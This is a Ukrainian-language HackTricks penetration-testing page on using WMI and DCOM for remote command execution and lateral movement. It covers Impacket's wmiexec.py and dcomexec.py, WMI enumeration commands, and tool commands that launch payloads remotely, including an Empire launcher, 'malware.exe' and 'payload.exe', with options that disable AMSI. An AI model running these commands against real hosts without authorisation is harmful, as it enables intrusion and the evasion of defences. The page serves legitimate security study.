# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Пояснення принципу роботи

Процеси можна запускати на хостах за допомогою WMI, якщо відомі ім’я користувача та пароль або хеш. Wmiexec виконує команди за допомогою WMI, забезпечуючи напівінтерактивну роботу в оболонці.

**dcomexec.py:** Використовуючи різні кінцеві точки DCOM, цей скрипт пропонує напівінтерактивну оболонку, подібну до `wmiexec.py`. Значення `-object` вибирає кінцеву точку; серед підтримуваних об’єктів — `MMC20.Application`, `ShellWindows` і `ShellBrowserWindow`. Останній реалізує методику Shell Browser Window, описану в оригінальному посібнику.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Отримання виводу WMI за допомогою Impacket

`wmiexec.py` викликає `Win32_Process.Create` через DCOM/WMI, використовуючи наданий обліковий запис адміністратора. За замовчуванням він перенаправляє stdout і stderr до тимчасового файлу, ім’я якого починається з `__`, після якого йде позначка часу, у спільному ресурсі `ADMIN$` цільового комп’ютера, зчитує його через SMB, а потім видаляє. Отже, для отримання виводу потрібен доступ через DCOM, а також спільний ресурс, доступний для запису віддаленому процесу та для читання через SMB. Параметр `-share` дає змогу вибрати інший спільний ресурс для виводу; `-nooutput` виконує команду, не встановлюючи SMB-з’єднання й не отримуючи вивід.<sup>[[4]](#references)</sup>

Отже, виявлений файл `__` у `ADMIN$` може бути тимчасовим артефактом результату виконання команди, а не підготовленим виконуваним файлом.<sup>[[4]](#references)[[5]](#references)</sup> У згаданому випадку для команд, виконаних через DCOM/CIM, окремо використовували [значення реєстру Windows для підготовки та повернення даних](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return); це не типовий шлях виводу `wmiexec.py` через SMB.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Основи WMI

### <span class="translation-source-anchor" id="namespace"></span>Простір імен

Структурований у вигляді ієрархії каталогів, контейнер верхнього рівня WMI — це \root, під яким організовано додаткові каталоги, що називаються просторами імен.<sup>[[1]](#references)</sup>
Команди для перегляду списку просторів імен:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Класи в просторі імен можна вивести за допомогою:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Класи**

Знання назви класу WMI, наприклад win32_process, і простору імен, у якому він міститься, має вирішальне значення для будь-якої операції WMI.
Команди для виведення списку класів, що починаються з `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Виклик класу:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Методи

Методи, тобто одна або кілька виконуваних функцій класів WMI, можна виконувати.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Перерахування WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Стан служби WMI

Команди для перевірки, чи функціонує служба WMI:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Відомості про систему та процеси

Збирання системної інформації та відомостей про процеси за допомогою WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Для зловмисників WMI є потужним інструментом для перерахування конфіденційних даних про системи або домени.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Віддалене опитування WMI для отримання певної інформації, наприклад про локальних адміністраторів або користувачів, які ввійшли в систему, можливе за умови ретельного формування команд.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Ручне віддалене опитування WMI**

Приховано визначити локальних адміністраторів на віддаленій машині та користувачів, які ввійшли в систему, можна за допомогою певних WMI-запитів. `wmic` також підтримує читання з текстового файла для одночасного виконання команд на кількох вузлах.<sup>[[1]](#references)</sup>

Щоб віддалено запустити процес через WMI, наприклад розгорнути агент Empire, використовують таку структуру команди; про успішне виконання свідчить значення повернення "0":<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Цей процес демонструє можливості WMI для віддаленого виконання команд і переліку систем, підкреслюючи його корисність як для системного адміністрування, так і для тестування на проникнення.

## <span class="translation-source-anchor" id="automatic-tools"></span>Автоматизовані інструменти

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Також можна використати **Impacket's `wmiexec`**.


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Використання облікових даних для захоплення Windows-машин — частина 3 (WMI та WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket — dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Посібник для початківців з набору інструментів Impacket, частина 1 — Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket — wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender — програма-вимагач 3AM атакує європейські школи](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
